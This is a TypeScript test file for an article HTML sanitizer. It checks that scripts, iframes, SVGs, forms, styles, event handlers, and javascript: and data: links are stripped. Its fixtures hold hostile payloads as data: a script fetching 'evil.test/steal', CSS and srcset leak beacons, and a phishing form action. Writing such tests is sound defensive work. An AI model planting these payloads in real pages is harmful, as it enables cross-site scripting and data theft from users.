import { describe, expect, test } from "bun:test";
import { htmlToPlainSummary, sanitizeArticleHtml } from "../../src/parser/sanitizer.ts";

describe("sanitizeArticleHtml security invariants", () => {
  test("strips scripts, iframes, svgs, forms, styles, comments, and event handlers", () => {
    const hostile = `
      <!-- hidden comment -->
      <p onclick="alert(1)" style="background:url(https://evil.test/leak)">Safe <strong>text</strong></p>
      <script>fetch("https://evil.test/steal")</script>
      <style>body { background: url(https://evil.test/css) }</style>
      <iframe src="https://evil.test/frame"></iframe>
      <svg onload="alert(2)"><script>alert(3)</script></svg>
      <form action="https://evil.test/phish"><input name="pw" /></form>
      <a href="javascript:alert(4)">Bad link</a>
      <a href="data:text/html,<script>alert(5)</script>">Data link</a>
      <picture>
        <source srcset="https://evil.test/leak-2x.webp 2x" />
        <img src="https://cdn.example.com/ok.png" srcset="https://evil.test/leak.png 2x" onerror="alert(6)" />
      </picture>
    `;

    const clean = sanitizeArticleHtml(hostile, {
      baseUrl: "https://example.com/post",
      rewriteImageUrl: (u) => `/proxy?u=${encodeURIComponent(u)}`,
    });

    expect(clean).toContain("<p>Safe <strong>text</strong></p>");
    expect(clean).toContain("/proxy?u=https%3A%2F%2Fcdn.example.com%2Fok.png");
    expect(clean).not.toContain("<script");
    expect(clean).not.toContain("<style");
    expect(clean).not.toContain("<iframe");
    expect(clean).not.toContain("<svg");
    expect(clean).not.toContain("<form");
    expect(clean).not.toContain("<source");
    expect(clean).not.toContain("onclick");
    expect(clean).not.toContain("onerror");
    expect(clean).not.toContain("onload");
    expect(clean).not.toContain("srcset");
    expect(clean).not.toContain("javascript:");
    expect(clean).not.toContain("evil.test");
    expect(clean).not.toContain("<!--");
  });

  test("strips target and rel from anchors without a valid href and removes script text in summaries", () => {
    const html = '<a href="javascript:alert(1)" target="_top" rel="opener">Bad</a>';
    const clean = sanitizeArticleHtml(html, { baseUrl: "https://example.com/" });
    expect(clean).toBe("<a>Bad</a>");

    const summary = htmlToPlainSummary(
      "<style>.x{color:red}</style><script>steal()</script><p>Clean   summary\ntext</p>",
    );
    expect(summary).toBe("Clean summary text");
  });
});
